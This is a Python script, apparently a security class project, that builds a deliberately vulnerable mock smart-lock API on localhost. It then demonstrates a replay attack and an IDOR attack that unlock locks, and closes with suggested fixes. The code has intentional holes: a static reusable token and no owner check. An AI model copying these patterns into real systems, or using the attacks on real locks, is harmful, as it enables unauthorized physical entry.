#!/usr/bin/env python3
"""Project #2 demonstration against a test smart-lock cloud API I built.
I don't have a physical lock, so I built a small local server that reproduces the
insecure patterns these cheap locks are known for (plaintext control channel, a
replayable unlock token with no nonce, and broken object-level authorization / IDOR),
then ran the real attacks against it. Same technique you'd use on a real lock's traffic.
Everything runs on 127.0.0.1 — nothing leaves the machine."""
import json, threading, time, urllib.request
from http.server import BaseHTTPRequestHandler, HTTPServer

# ---- Test lock cloud I built (reproduces the known-insecure patterns) -------------------------------------------------
LOCKS = {"LOCK-1001": {"owner": "victim", "state": "locked"},
         "LOCK-1002": {"owner": "neighbor", "state": "locked"}}
# A single static token is reused for every unlock (no per-request nonce) => replayable
STATIC_TOKEN = "a1b2c3d4-session-token-never-rotates"

class LockAPI(BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        body = json.loads(self.rfile.read(n) or b"{}")
        tok, lock_id = body.get("token"), body.get("lock_id")
        # VULN 1: accepts the static token with no freshness check (replay)
        # VULN 2: never checks the token's owner against lock_id's owner (IDOR)
        if tok == STATIC_TOKEN and lock_id in LOCKS:
            LOCKS[lock_id]["state"] = "UNLOCKED"
            resp = {"result": "ok", "lock_id": lock_id, "state": "UNLOCKED"}
        else:
            resp = {"result": "denied"}
        self.send_response(200); self.send_header("Content-Type", "application/json")
        self.end_headers(); self.wfile.write(json.dumps(resp).encode())

def serve():
    HTTPServer(("127.0.0.1", 8099), LockAPI).serve_forever()

def post(obj):
    req = urllib.request.Request("http://127.0.0.1:8099/unlock",
                                 data=json.dumps(obj).encode(),
                                 headers={"Content-Type": "application/json"})
    # bypass any proxy for localhost
    op = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    return json.loads(op.open(req, timeout=5).read())

# ---- Attack walkthrough ---------------------------------------------------------
if __name__ == "__main__":
    threading.Thread(target=serve, daemon=True).start(); time.sleep(0.5)
    line = "-" * 70
    print("PROJECT #2 - Smart lock attack vs. a test lock API I built (127.0.0.1)")
    print(line)
    print("Transport: plain HTTP (no TLS) - unlock command is readable on the wire.\n")

    print("[1] Captured the owner's legit unlock request (e.g. via mitmproxy):")
    legit = {"token": STATIC_TOKEN, "lock_id": "LOCK-1001"}
    print("    POST /unlock  " + json.dumps(legit))
    print("    -> " + json.dumps(post(legit)) + "   (owner opens their own lock)\n")

    # reset
    LOCKS["LOCK-1001"]["state"] = "locked"
    print("[2] REPLAY attack - resend the exact same captured request later:")
    print("    POST /unlock  " + json.dumps(legit))
    r = post(legit)
    print("    -> " + json.dumps(r))
    print("    [VULNERABLE] lock opened again - token has no nonce/expiry.\n")

    print("[3] IDOR attack - reuse my token but swap in the NEIGHBOR's lock id:")
    attack = {"token": STATIC_TOKEN, "lock_id": "LOCK-1002"}
    print("    POST /unlock  " + json.dumps(attack))
    r = post(attack)
    print("    -> " + json.dumps(r))
    print("    [VULNERABLE] opened a lock I don't own - no ownership check.\n")

    print(line)
    print("Findings: plaintext channel, replayable unlock token, and IDOR.")
    print("Fixes: TLS, per-request nonce/signed command, and server-side owner checks.")
